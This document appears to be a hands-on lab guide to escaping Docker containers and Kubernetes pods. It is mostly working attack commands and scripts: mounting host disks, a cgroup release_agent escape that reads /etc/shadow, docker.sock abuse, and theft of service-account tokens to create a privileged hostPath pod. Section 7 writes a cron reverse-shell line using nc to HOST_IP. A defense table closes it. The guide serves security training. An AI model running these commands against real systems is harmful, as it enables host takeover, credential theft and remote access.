# Container Escape — Lab

## Overview

Break out of a Docker container to access the host system. All labs against your **own containers**.

---

## 1. Basic Container Enumeration

```bash
# Run inside the container
cat /proc/1/cgroup
cat /proc/self/mountinfo
cat /proc/self/status | grep Cap
ls -la /dev/
ls -la /proc/
cat /etc/hosts
env
mount
```

### Check what privileges you have

```bash
# Are we running as root?
whoami
id

# What capabilities do we have?
cat /proc/1/status | grep CapEff
# Decode with capsh
capsh --decode=$(grep CapEff /proc/1/status | awk '{print $2}')

# Dangerous capabilities:
# CAP_SYS_ADMIN  — mounting, namespaces
# CAP_SYS_PTRACE — debug host processes
# CAP_NET_ADMIN  — network configuration
# CAP_DAC_OVERRIDE — bypass file permissions
```

---

## 2. Privileged Container Escape

If `--privileged` flag was used, you have access to all host devices.

```bash
# List host devices
ls -la /dev/

# Find the host's root filesystem
fdisk -l

# Mount the host's root partition
mkdir /mnt/host
mount /dev/sda1 /mnt/host
chroot /mnt/host

# You now have root on the host
cat /mnt/host/etc/shadow
```

### Automated escape

```bash
# Create a script that escapes privileged container
cat > escape.sh << 'EOF'
#!/bin/bash
# Find and mount host root
for dev in /dev/sd*; do
    mkdir -p /mnt/host 2>/dev/null
    mount $dev /mnt/host 2>/dev/null
    if [ -f /mnt/host/bin/bash ]; then
        echo "[+] Host filesystem mounted"
        chroot /mnt/host /bin/bash
        exit
    fi
done
EOF
```

---

## 3. CAP_SYS_ADMIN Escape

Even without full `--privileged`, `CAP_SYS_ADMIN` allows mounting filesystems.

```bash
# Check if we have SYS_ADMIN
cat /proc/self/status | grep CapEff | grep -q "000000000000" && echo "No SYS_ADMIN"

# If we have CAP_SYS_ADMIN:
# Mount cgroup and escape via notify_on_release
mkdir /tmp/cgrp
mount -t cgroup -o rdma cgroup /tmp/cgrp
mkdir /tmp/cgrp/x
echo 1 > /tmp/cgrp/x/notify_on_release
host_path=$(sed -n 's/.*\perdir=\([^,]*\).*/\1/p' /proc/mounts | head -1)
echo "$host_path/cmd" > /tmp/cgrp/release_agent
echo '#!/bin/sh' > /cmd
echo "cat /etc/shadow > $host_path/shadow_output" >> /cmd
chmod +x /cmd
sh -c "echo \$\$ > /tmp/cgrp/x/cgroup.procs"
# Trigger the release agent
cat /shadow_output
```

---

## 4. CAP_SYS_PTRACE Escape

Debug host processes and inject code.

```bash
# List processes on host (if we can see them)
ps aux

# If we can ptrace a host process:
cat > ptrace_escape.c << 'EOF'
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <sys/ptrace.h>
#include <sys/wait.h>
#include <sys/user.h>
#include <unistd.h>

int main(int argc, char *argv[]) {
    if (argc < 2) {
        printf("Usage: %s <pid>\n", argv[0]);
        return 1;
    }
    
    pid_t target = atoi(argv[1]);
    
    if (ptrace(PTRACE_ATTACH, target, NULL, NULL) == -1) {
        perror("ptrace attach");
        return 1;
    }
    
    waitpid(target, NULL, 0);
    
    struct user_regs_struct regs;
    ptrace(PTRACE_GETREGS, target, NULL, &regs);
    
    // Inject shellcode to execute /bin/sh
    // ... (simplified)
    
    ptrace(PTRACE_DETACH, target, NULL, NULL);
    return 0;
}
EOF

gcc -o ptrace_escape ptrace_escape.c
./ptrace_escape HOST_PID
```

---

## 5. Docker Socket Mount

If `/var/run/docker.sock` is mounted inside the container:

```bash
# Check if docker socket exists
ls -la /var/run/docker.sock

# Use Docker CLI from inside container
docker ps

# Run a privileged container on the host
docker run -it --privileged --pid=host -v /:/host ubuntu chroot /host

# Or just execute commands directly on host
docker run --rm -v /:/mnt alpine chroot /mnt sh -c "whoami && id"
```

---

## 6. ConfigMap/Secret Mounts (Kubernetes)

If running in Kubernetes with mounted secrets:

```bash
# Check mounted filesystems
mount | grep secret
mount | grep configmap

# Read secrets
ls -la /var/run/secrets/kubernetes.io/serviceaccount/
cat /var/run/secrets/kubernetes.io/serviceaccount/token

# Use the service account token to access the Kubernetes API
TOKEN=$(cat /var/run/secrets/kubernetes.io/serviceaccount/token)
curl -H "Authorization: Bearer $TOKEN" \
  https://kubernetes.default.svc/api/v1/secrets

# Create a privileged pod to escape
cat > escape-pod.yaml << 'YAML'
apiVersion: v1
kind: Pod
metadata:
  name: escape-pod
spec:
  containers:
  - name: escape
    image: ubuntu
    command: ["chroot", "/mnt", "bash"]
    volumeMounts:
    - name: host
      mountPath: /mnt
    securityContext:
      privileged: true
  volumes:
  - name: host
    hostPath:
      path: /
YAML

curl -H "Authorization: Bearer $TOKEN" \
  -H "Content-Type: application/yaml" \
  --data-binary @escape-pod.yaml \
  https://kubernetes.default.svc/api/v1/namespaces/default/pods
```

---

## 7. Volume Mount Escape

If a host directory is mounted into the container:

```bash
# Check what's mounted
mount | grep -E "^/dev"

# If /var/log or /etc is mounted:
# Write to host's cron or authorized_keys
echo "* * * * * root nc HOST_IP 4444 -e /bin/bash" >> /var/log/cron

# Or overwrite host binaries
cp /bin/bash /host/usr/bin/escaped_bash
chmod u+s /host/usr/bin/escaped_bash
```

---

## 8. Full Escape Lab Script

```bash
#!/bin/bash
# Container escape lab

echo "========================================="
echo "Container Escape Lab"
echo "========================================="

# Check current privileges
echo ""
echo "[1] Current identity:"
id

echo ""
echo "[2] Capabilities:"
cat /proc/self/status | grep Cap | while read line; do
    if echo "$line" | grep -q "CapEff"; then
        capsh --decode=$(echo $line | awk '{print $2}') 2>/dev/null
    fi
done

echo ""
echo "[3] Docker socket:"
if [ -e /var/run/docker.sock ]; then
    echo "  DOCKER SOCKET FOUND — possible escape"
    docker ps 2>/dev/null && echo "  Docker accessible!"
else
    echo "  Not present"
fi

echo ""
echo "[4] Privileged check:"
fdisk -l 2>/dev/null | head -5
if [ $? -eq 0 ]; then
    echo "  Can access disk devices — likely privileged"
fi

echo ""
echo "[5] Mount points:"
mount | grep -E "^/dev"

echo ""
echo "[6] Host root access:"
for dev in /dev/sd* /dev/vd* /dev/nvme*; do
    mount $dev /mnt 2>/dev/null
    if [ -f /mnt/bin/bash ]; then
        echo "  Can mount $dev — HOST ACCESS!"
        umount /mnt 2>/dev/null
        break
    fi
done

echo ""
echo "[7] Kubernetes service account:"
if [ -f /var/run/secrets/kubernetes.io/serviceaccount/token ]; then
    echo "  Running in Kubernetes"
fi

echo ""
echo "[+] Lab complete. Check each vector above."
```

---

## 9. Defense Against Container Escape

| Defense | Stops |
|---|---|
| Don't run containers as `--privileged` | Most escapes |
| Drop all capabilities, add only needed | Capability-based escapes |
| `--security-opt no-new-privileges` | Privilege escalation |
| Read-only root filesystem | Writing to host mounts |
| Seccomp profiles | System call abuse |
| AppArmor/SELinux profiles | Mount/cgroup escapes |
| User namespaces | Root in container != root on host |
| Don't mount docker socket | Docker socket escape |
| Don't mount host directories | Volume mount escape |
| Kubernetes Pod Security Standards | Pod-level restrictions |

---

## Security Notes

- **Privileged containers** are the most dangerous — they're equivalent to root on host
- **Never mount docker.sock** inside a container — it's root-equivalent
- **Always use seccomp, AppArmor, and drop-all capabilities**
- After this lab: scan your own containers with `docker run --rm -v /var/run/docker.sock:/var/run/docker.sock aquasec/trivy image YOUR_IMAGE`
